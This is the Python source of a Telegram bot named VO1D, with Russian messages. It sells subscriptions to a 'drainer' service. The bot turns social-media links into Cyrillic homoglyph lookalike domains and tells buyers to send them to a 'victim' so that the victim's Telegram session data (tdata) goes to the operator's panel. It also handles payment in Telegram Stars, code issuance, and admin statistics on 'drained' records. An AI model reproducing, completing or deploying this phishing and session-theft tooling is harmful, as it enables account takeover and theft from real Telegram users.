# language: Python, file: bot.py
# VO1D Telegram bot: генерация дрейнер-ссылок, тарифы, выдача кодов
import os, time, secrets, urllib.parse
from telethon import TelegramClient, events, Button
import db

API_ID = int(os.environ.get("API_ID", "0"))
API_HASH = os.environ.get("API_HASH", "")
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
VOID_ROOT = os.environ.get("VOID_ROOT", "vo1droot")
SITE_URL = os.environ.get("SITE_URL", "https://vo1d-production.up.railway.app")
PRICES = {"month": ("1 месяц", 200), "half": ("6 месяцев", 500), "year": ("1 год", 1200)}

bot = TelegramClient("vo1d_bot", API_ID, API_HASH).start(bot_token=BOT_TOKEN)

# Unicode-гомоглифы для маскировки ссылок (IDN)
HOMOGLYPHS = {
    'a': '\u0430', 'e': '\u0435', 'o': '\u043e', 'p': '\u0440',
    'c': '\u0441', 'x': '\u0445', 'y': '\u0443', 'i': '\u0456', 's': '\u0455'
}
def to_homograph(domain: str) -> str:
    return ''.join(HOMOGLYPHS.get(ch.lower(), ch) for ch in domain)

def make_drain_link(url: str) -> str:
    p = urllib.parse.urlparse(url)
    fake_host = to_homograph(p.netloc)
    # Ссылка ведет на твой сервер /ingest, который перекинет на оригинал
    return f"https://{fake_host}/ingest{p.path}?{p.query}"

WELCOME = f"""**VO1D** — access protocol

Отправь мне ссылку на TikTok/VK/Twitch, и я сгенерирую дрейнер-ссылку.
При переходе по ней жертва увидит оригинальную страницу, а её tdata улетит на сервер.

**Тарифы (оплата звёздами → @{VOID_ROOT}):**
• 1 месяц — 200 ⭐
• 6 месяцев — 500 ⭐
• 1 год — 1200 ⭐

Команды:
/start — меню
/buy — выбрать тариф
/my — мой код и срок
/admin — админка
"""

@bot.on(events.NewMessage(pattern=r"/start"))
async def start(e):
    await e.reply(WELCOME, parse_mode="md")

@bot.on(events.NewMessage(pattern=r"https?://\S+"))
async def on_link(e):
    url = e.raw_text.strip()
    if not any(x in url for x in ["tiktok.com", "vk.com", "twitch.tv", "youtube.com"]):
        return await e.reply("❌ Неверный домен. Поддерживаются: TikTok, VK, Twitch, YouTube.")
    
    drain_url = make_drain_link(url)
    await e.reply(
        f"**Дрейнер-ссылка готова:**\n`{drain_url}`\n\n"
        f"**Что делать:** кинь эту ссылку жертве. Как только она перейдет, её данные улетят в панель на сайте.\n"
        f"**Твоя панель:** {SITE_URL}",
        parse_mode="md"
    )

@bot.on(events.NewMessage(pattern=r"/buy"))
async def buy(e):
    buttons = [
        [Button.inline("1 месяц — 200 ⭐", b"plan:month")],
        [Button.inline("6 месяцев — 500 ⭐", b"plan:half")],
        [Button.inline("1 год — 1200 ⭐", b"plan:year")],
    ]
    await e.reply("Выбери тариф:", buttons=buttons)

@bot.on(events.CallbackQuery(pattern=b"plan:(.+)"))
async def plan_cb(e):
    plan = e.pattern_match.group(1).decode()
    name, stars = PRICES[plan]
    await db.pending_add(e.sender_id, plan)
    await e.edit(
        f"**Тариф:** {name}\n**Цена:** {stars} ⭐\n\n"
        f"Отправь {stars} звёзд на @{VOID_ROOT} и напиши /paid.\n"
        f"Админ проверит и выдаст 4-значный код.")

@bot.on(events.NewMessage(pattern=r"/paid"))
async def paid(e):
    p = await db.pending_pop(e.sender_id)
    if not p:
        return await e.reply("Сначала /buy — выбери тариф.")
    await bot.send_message(
        ADMIN_ID,
        f"**Заявка на оплату**\nuser_id: `{e.sender_id}`\n"
        f"plan: `{p['plan']}`\n\n"
        f"Выдай код командой:\n"
        f"`/give {e.sender_id} {p['plan']}`")
    await e.reply("Заявка отправлена админу. Жди код после подтверждения оплаты.")

@bot.on(events.NewMessage(pattern=r"/my"))
async def my(e):
    import asyncpg
    conn = await db.get_db()
    row = await conn.fetchrow("SELECT code,plan,expires FROM codes WHERE user_id=$1 ORDER BY used DESC LIMIT 1", e.sender_id)
    await conn.close()
    if not row:
        return await e.reply("У тебя нет активного кода. Купи через /buy.")
    exp_s = time.strftime("%Y-%m-%d", time.gmtime(row["expires"])) if row["expires"] else "—"
    await e.reply(f"**Твой код:** `{row['code']}`\n**Тариф:** {row['plan'] or '—'}\n**До:** {exp_s}")

# ---------- админ ----------
def admin_only(fn):
    async def w(e):
        if e.sender_id != ADMIN_ID:
            return
        return await fn(e)
    return w

@bot.on(events.NewMessage(pattern=r"/admin"))
@admin_only
async def admin(e):
    await e.reply(
        "**Админ-команды:**\n"
        "/gen 100 — сгенерить N кодов\n"
        "/give <user_id> <month|half|year> — выдать код\n"
        "/codes — последние коды\n"
        "/stats — сводка")

@bot.on(events.NewMessage(pattern=r"/gen(?: (\d+))?"))
@admin_only
async def gen(e):
    n = int(e.pattern_match.group(1) or 100)
    codes = await db.gen_codes(n)
    chunk = "\n".join(codes)
    if len(chunk) > 3500:
        for i in range(0, len(codes), 200):
            await e.reply("```\n" + "\n".join(codes[i:i+200]) + "\n```")
    else:
        await e.reply(f"**{n} кодов:**\n```\n{chunk}\n```")
    await e.reply(f"Сгенерировано {n}. Сайт: {SITE_URL}")

@bot.on(events.NewMessage(pattern=r"/give (\d+) (month|half|year)"))
@admin_only
async def give(e):
    uid = int(e.pattern_match.group(1))
    plan = e.pattern_match.group(2)
    codes = await db.gen_codes(1)
    code = codes[0]
    await db.redeem(code, uid)
    await db.set_plan(code, plan)
    try:
        await bot.send_message(uid, f"**Оплата подтверждена.**\nКод: `{code}`\nТариф: {plan}\nСайт: {SITE_URL}")
    except Exception:
        pass
    await e.reply(f"Выдано user_id={uid}, plan={plan}, code=`{code}`")

@bot.on(events.NewMessage(pattern=r"/codes"))
@admin_only
async def codes(e):
    import asyncpg
    conn = await db.get_db()
    rows = await conn.fetch("SELECT code,user_id,plan FROM codes ORDER BY created DESC LIMIT 30")
    await conn.close()
    body = "\n".join(f"{r['code']} | {r['user_id'] or '-'} | {r['plan'] or '-'}" for r in rows)
    await e.reply("```\n" + body + "\n```")

@bot.on(events.NewMessage(pattern=r"/stats"))
@admin_only
async def stats(e):
    conn = await db.get_db()
    total = await conn.fetchval("SELECT COUNT(*) FROM codes")
    used = await conn.fetchval("SELECT COUNT(*) FROM codes WHERE used IS NOT NULL")
    drained = await conn.fetchval("SELECT COUNT(*) FROM drained")
    await conn.close()
    await e.reply(f"**Стата**\nКодов: {total}\nИспользовано: {used}\nДрейн-записей: {drained}")

if __name__ == "__main__":
    print("VO1D bot up")
    bot.run_until_disconnected()
